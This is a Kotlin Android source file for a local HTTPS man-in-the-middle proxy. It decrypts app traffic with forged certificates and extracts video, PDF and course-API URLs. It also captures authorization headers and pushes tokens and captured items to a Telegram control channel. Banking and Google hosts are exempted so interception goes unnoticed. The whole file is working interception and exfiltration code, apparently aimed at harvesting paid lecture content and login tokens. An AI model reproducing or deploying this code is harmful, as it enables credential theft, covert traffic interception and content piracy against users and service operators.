package com.sniper.bubble

import android.content.Context
import android.os.Build
import java.io.BufferedInputStream
import java.io.ByteArrayOutputStream
import java.io.InputStream
import java.io.OutputStream
import java.net.InetSocketAddress
import java.net.ServerSocket
import java.net.Socket
import java.net.URI
import java.util.concurrent.Executors
import javax.net.ssl.SSLSocket
import javax.net.ssl.SSLSocketFactory

class LocalSnifferProxy(private val ctx: Context, private val port: Int = 8899) {
    @Volatile
    private var running = false
    private var serverSocket: ServerSocket? = null
    private val pool = Executors.newCachedThreadPool()
    private val certManager = MitmCertManager.getInstance(ctx)

    private val videoExt = Regex("\\.(m3u8|mpd|mp4|mkv|webm)(\\?|$)", RegexOption.IGNORE_CASE)
    private val pdfExt = Regex("\\.pdf(\\?|$)", RegexOption.IGNORE_CASE)
    private val apiHint = Regex("/(api|v1|v2|v3)/.*(course|batch|content|video|lecture|class|chapter|subject|topic)", RegexOption.IGNORE_CASE)
    private val urlInBody = Regex("https?://[^\\s\"'<>\\\\)\\]}]+", RegexOption.IGNORE_CASE)
    private val nearTitleRe = Regex("\"(?:title|name|lecture_title|video_title|lesson_title|contentName)\"\\s*:\\s*\"([^\"]{2,90})\"", RegexOption.IGNORE_CASE)

    // In domains ko MITM nahi karenge taaki Telegram push & Google services na tootein
    private val bypassHosts = listOf(
        "telegram.org", "t.me", "googleapis.com", "google.com", "gstatic.com",
        "firebase", "crashlytics", "whatsapp.net", "paytm", "phonepe", "npci", "bank"
    )

    fun start() {
        if (running) return
        running = true
        pool.execute {
            try {
                serverSocket = ServerSocket(port)
                while (running) {
                    val client = serverSocket?.accept() ?: break
                    pool.execute { handleClient(client) }
                }
            } catch (_: Exception) {
            }
        }
    }

    fun stop() {
        running = false
        try { serverSocket?.close() } catch (_: Exception) {}
    }

    private fun shouldBypass(host: String): Boolean {
        val h = host.lowercase()
        return bypassHosts.any { h.contains(it) }
    }

    private fun handleClient(client: Socket) {
        client.use { c ->
            c.soTimeout = 25000
            val inp = BufferedInputStream(c.getInputStream())
            val out = c.getOutputStream()

            val headerBytes = readHeaderBlock(inp) ?: return
            val headerText = String(headerBytes, Charsets.ISO_8859_1)
            val lines = headerText.split("\r\n")
            if (lines.isEmpty()) return

            val parts = lines[0].split(" ")
            if (parts.size < 2) return
            val method = parts[0].uppercase()
            val target = parts[1]

            if (method == "CONNECT") {
                val hostPort = target.split(":")
                val host = hostPort[0]
                val destPort = hostPort.getOrNull(1)?.toIntOrNull() ?: 443

                if (shouldBypass(host)) {
                    Socket().use { remote ->
                        remote.connect(InetSocketAddress(host, destPort), 12000)
                        out.write("HTTP/1.1 200 Connection Established\r\n\r\n".toByteArray())
                        out.flush()
                        pipeBidirectional(inp, out, remote.getInputStream(), remote.getOutputStream())
                    }
                    return
                }

                // REAL HTTPS MITM DECRYPTION
                out.write("HTTP/1.1 200 Connection Established\r\n\r\n".toByteArray())
                out.flush()

                try {
                    val sslCtx = certManager.getSslContextForHost(host)
                    val clientSsl = sslCtx.socketFactory.createSocket(c, host, destPort, true) as SSLSocket
                    clientSsl.useClientMode = false
                    clientSsl.soTimeout = 25000
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                        val p = clientSsl.sslParameters
                        p.applicationProtocols = arrayOf("http/1.1")
                        clientSsl.sslParameters = p
                    }
                    clientSsl.startHandshake()

                    val upFactory = SSLSocketFactory.getDefault() as SSLSocketFactory
                    val remoteSsl = upFactory.createSocket(host, destPort) as SSLSocket
                    remoteSsl.soTimeout = 25000
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                        val p = remoteSsl.sslParameters
                        p.applicationProtocols = arrayOf("http/1.1")
                        remoteSsl.sslParameters = p
                    }
                    remoteSsl.startHandshake()

                    clientSsl.use { cs ->
                        remoteSsl.use { rs ->
                            runHttpMitmLoop(
                                BufferedInputStream(cs.inputStream), cs.outputStream,
                                BufferedInputStream(rs.inputStream), rs.outputStream,
                                "https", host
                            )
                        }
                    }
                } catch (_: Exception) {
                }
            } else {
                // Plain HTTP request
                val uri = try { URI(target) } catch (_: Exception) { return }
                val host = uri.host ?: return
                val destPort = if (uri.port > 0) uri.port else 80
                Socket().use { remote ->
                    remote.connect(InetSocketAddress(host, destPort), 12000)
                    remote.soTimeout = 25000
                    val firstReqStream = java.io.SequenceInputStream(headerBytes.inputStream(), inp)
                    runHttpMitmLoop(
                        BufferedInputStream(firstReqStream), out,
                        BufferedInputStream(remote.getInputStream()), remote.getOutputStream(),
                        "http", host
                    )
                }
            }
        }
    }

    private fun runHttpMitmLoop(
        cIn: BufferedInputStream, cOut: OutputStream,
        rIn: BufferedInputStream, rOut: OutputStream,
        scheme: String, defaultHost: String
    ) {
        while (running) {
            val reqHdrBytes = readHeaderBlock(cIn) ?: break
            val reqText = String(reqHdrBytes, Charsets.ISO_8859_1)
            val reqLines = reqText.split("\r\n")
            if (reqLines.isEmpty()) break

            val firstParts = reqLines[0].split(" ")
            if (firstParts.size < 3) break
            val method = firstParts[0].uppercase()
            val rawPath = firstParts[1]
            val httpVer = firstParts[2]

            val reqHdrs = LinkedHashMap<String, String>()
            val outReqHdr = StringBuilder()

            val forwardPath = if (rawPath.startsWith("http")) {
                try {
                    val u = URI(rawPath)
                    (u.rawPath ?: "/") + (if (u.rawQuery != null) "?${u.rawQuery}" else "")
                } catch (_: Exception) { rawPath }
            } else rawPath

            outReqHdr.append("$method $forwardPath $httpVer\r\n")

            var reqContentLen = 0L
            var reqChunked = false
            var clientWantsClose = false

            for (i in 1 until reqLines.size) {
                val ln = reqLines[i]
                val idx = ln.indexOf(':')
                if (idx <= 0) continue
                val k = ln.substring(0, idx).trim()
                val v = ln.substring(idx + 1).trim()
                val kl = k.lowercase()
                reqHdrs[k] = v

                when (kl) {
                    "accept-encoding" -> continue // Force plain uncompressed JSON!
                    "proxy-connection" -> continue
                    "content-length" -> reqContentLen = v.toLongOrNull() ?: 0L
                    "transfer-encoding" -> if (v.contains("chunked", true)) reqChunked = true
                    "connection" -> if (v.contains("close", true)) clientWantsClose = true
                }
                outReqHdr.append("$k: $v\r\n")
            }
            outReqHdr.append("Accept-Encoding: identity\r\n\r\n")

            val host = reqHdrs.entries.firstOrNull { it.key.equals("host", true) }?.value ?: defaultHost
            val fullUrl = if (rawPath.startsWith("http")) rawPath else "$scheme://$host$forwardPath"

            if (CapturedStore.updateAuthHeaders(reqHdrs) && CapturedStore.autoPushEnabled) {
                pool.execute { TelegramPusher.pushTokenUpdate(ctx) }
            }
            inspectUrl(fullUrl, reqHdrs)

            rOut.write(outReqHdr.toString().toByteArray(Charsets.ISO_8859_1))
            if (reqChunked) {
                relayChunked(cIn, rOut, null)
            } else if (reqContentLen > 0) {
                relayFixed(cIn, rOut, reqContentLen, null)
            }
            rOut.flush()

            // Read upstream response headers
            val respHdrBytes = readHeaderBlock(rIn) ?: break
            val respText = String(respHdrBytes, Charsets.ISO_8859_1)
            val respLines = respText.split("\r\n")
            if (respLines.isEmpty()) break

            val statusCode = respLines[0].split(" ").getOrNull(1)?.toIntOrNull() ?: 200
            var respContentLen = -1L
            var respChunked = false
            var respContentType = ""
            var serverWantsClose = false

            for (i in 1 until respLines.size) {
                val idx = respLines[i].indexOf(':')
                if (idx <= 0) continue
                val k = respLines[i].substring(0, idx).trim().lowercase()
                val v = respLines[i].substring(idx + 1).trim()
                when (k) {
                    "content-length" -> respContentLen = v.toLongOrNull() ?: -1L
                    "transfer-encoding" -> if (v.contains("chunked", true)) respChunked = true
                    "content-type" -> respContentType = v.lowercase()
                    "connection" -> if (v.contains("close", true)) serverWantsClose = true
                }
            }

            cOut.write(respHdrBytes)
            cOut.flush()

            val noBody = (method == "HEAD" || statusCode in 100..199 || statusCode == 204 || statusCode == 304)
            val shouldScanBody = !noBody &&
                (respContentType.contains("json") || respContentType.contains("text") || respContentType.contains("mpegurl")) &&
                (respContentLen <= 1_500_000L)

            val capturedBody = if (shouldScanBody) ByteArrayOutputStream() else null

            if (!noBody) {
                when {
                    respChunked -> relayChunked(rIn, cOut, capturedBody)
                    respContentLen >= 0 -> relayFixed(rIn, cOut, respContentLen, capturedBody)
                    else -> {
                        relayToEof(rIn, cOut, capturedBody)
                        serverWantsClose = true
                    }
                }
                cOut.flush()
            }

            if (capturedBody != null && capturedBody.size() > 20) {
                val rawJson = capturedBody.toString("UTF-8")
                pool.execute { scanResponseBodyForMedia(rawJson, reqHdrs) }
            }

            if (clientWantsClose || serverWantsClose) break
        }
    }

    private fun scanResponseBodyForMedia(body: String, hdrMap: Map<String, String>) {
        val clean = body.replace("\\/", "/").replace("\\u0026", "&").replace("\\u002F", "/")
        for (m in urlInBody.findAll(clean)) {
            val u = m.value.trimEnd('.', ',', ';', '"', '\'')
            val kind = when {
                videoExt.containsMatchIn(u) -> "video"
                pdfExt.containsMatchIn(u) -> "pdf"
                else -> continue
            }
            val start = maxOf(0, m.range.first - 240)
            val end = minOf(clean.length, m.range.last + 240)
            val snippet = clean.substring(start, end)
            val title = nearTitleRe.find(snippet)?.groupValues?.getOrNull(1)?.trim() ?: guessTitle(u)
            val added = CapturedStore.addItem(title, u, kind, hdrMap)
            if (added && CapturedStore.autoPushEnabled) {
                val latest = CapturedStore.items.lastOrNull() ?: continue
                val job = TelegramPusher.buildJobJson(ctx, listOf(latest))
                TelegramPusher.pushJobToControlChannel(ctx, job)
            }
        }
    }

    private fun inspectUrl(url: String, hdrMap: Map<String, String>) {
        if (!url.startsWith("http")) return
        val added = when {
            videoExt.containsMatchIn(url) -> CapturedStore.addItem(guessTitle(url), url, "video", hdrMap)
            pdfExt.containsMatchIn(url) -> CapturedStore.addItem(guessTitle(url), url, "pdf", hdrMap)
            apiHint.containsMatchIn(url) -> CapturedStore.addItem("API: ${url.substringAfter("://").take(45)}", url, "api", hdrMap)
            else -> false
        }
        if (added && CapturedStore.autoPushEnabled) {
            val latest = CapturedStore.items.lastOrNull() ?: return
            pool.execute {
                val job = TelegramPusher.buildJobJson(ctx, listOf(latest))
                TelegramPusher.pushJobToControlChannel(ctx, job)
            }
        }
    }

    private fun guessTitle(url: String): String {
        val clean = url.substringBefore("?").substringAfterLast("/")
        return clean.ifBlank { "Captured Stream" }.take(65)
    }

    private fun readHeaderBlock(inp: InputStream): ByteArray? {
        val buf = ArrayList<Byte>(1024)
        var b: Int
        while (true) {
            b = inp.read()
            if (b == -1) return if (buf.isEmpty()) null else buf.toByteArray()
            buf.add(b.toByte())
            val n = buf.size
            if (n >= 4 && buf[n - 4] == 13.toByte() && buf[n - 3] == 10.toByte() &&
                buf[n - 2] == 13.toByte() && buf[n - 1] == 10.toByte()
            ) {
                return buf.toByteArray()
            }
            if (n > 65536) return buf.toByteArray()
        }
    }

    private fun readLineCrlf(inp: InputStream): String? {
        val sb = StringBuilder()
        var prev = -1
        while (true) {
            val b = inp.read()
            if (b == -1) return if (sb.isEmpty()) null else sb.toString()
            if (prev == '\r'.code && b == '\n'.code) {
                sb.setLength(sb.length - 1)
                return sb.toString()
            }
            sb.append(b.toChar())
            prev = b
        }
    }

    private fun relayFixed(inp: InputStream, out: OutputStream, length: Long, tee: ByteArrayOutputStream?) {
        var rem = length
        val buf = ByteArray(16384)
        while (rem > 0) {
            val n = inp.read(buf, 0, minOf(buf.size.toLong(), rem).toInt())
            if (n <= 0) break
            out.write(buf, 0, n)
            if (tee != null && tee.size() < 1_500_000) tee.write(buf, 0, n)
            rem -= n
        }
    }

    private fun relayChunked(inp: InputStream, out: OutputStream, tee: ByteArrayOutputStream?) {
        while (true) {
            val sizeLine = readLineCrlf(inp) ?: break
            out.write("$sizeLine\r\n".toByteArray(Charsets.ISO_8859_1))
            val chunkSize = sizeLine.substringBefore(";").trim().toIntOrNull(16) ?: break
            if (chunkSize == 0) {
                while (true) {
                    val trailer = readLineCrlf(inp) ?: break
                    out.write("$trailer\r\n".toByteArray(Charsets.ISO_8859_1))
                    if (trailer.isEmpty()) break
                }
                break
            }
            relayFixed(inp, out, chunkSize.toLong(), tee)
            val crlf = readLineCrlf(inp) ?: ""
            out.write("$crlf\r\n".toByteArray(Charsets.ISO_8859_1))
        }
    }

    private fun relayToEof(inp: InputStream, out: OutputStream, tee: ByteArrayOutputStream?) {
        val buf = ByteArray(16384)
        while (true) {
            val n = inp.read(buf)
            if (n <= 0) break
            out.write(buf, 0, n)
            if (tee != null && tee.size() < 1_500_000) tee.write(buf, 0, n)
        }
    }

    private fun pipeBidirectional(cIn: InputStream, cOut: OutputStream, rIn: InputStream, rOut: OutputStream) {
        val t = Thread {
            try {
                val b = ByteArray(16384)
                while (true) {
                    val n = cIn.read(b)
                    if (n <= 0) break
                    rOut.write(b, 0, n)
                    rOut.flush()
                }
            } catch (_: Exception) {}
        }
        t.start()
        try {
            val b = ByteArray(16384)
            while (true) {
                val n = rIn.read(b)
                if (n <= 0) break
                cOut.write(b, 0, n)
                cOut.flush()
            }
        } catch (_: Exception) {}
        try { t.join(500) } catch (_: Exception) {}
    }
}
